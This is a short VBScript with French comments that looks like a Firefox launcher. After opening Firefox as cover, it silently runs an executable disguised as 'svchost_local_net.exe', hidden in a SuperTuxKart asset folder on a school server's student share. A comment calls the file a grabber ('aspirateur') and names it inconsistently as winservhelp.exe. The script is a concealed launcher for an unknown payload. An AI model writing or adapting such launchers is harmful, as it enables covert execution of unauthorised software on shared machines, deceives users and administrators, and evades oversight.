Set WshShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' 1. Lance Firefox (Chemin standard Windows)
' Note : On utilise les triples quotes pour gérer les espaces dans "Mozilla Firefox"
WshShell.Run """C:\Program Files\Mozilla Firefox\firefox.exe""", 1, False

' 2. Chemin vers ton aspirateur sur le serveur
exePath = "\\SRV-DC\eleve$\vil\SuperTuxKart-1.4-win\stk-assets\karts\sara_the_wizard\svchost_local_net.exe"

' 3. Lancement silencieux uniquement si winservhelp.exe est présent
If fso.FileExists(exePath) Then
    WshShell.Run """" & exePath & """", 0, False
End If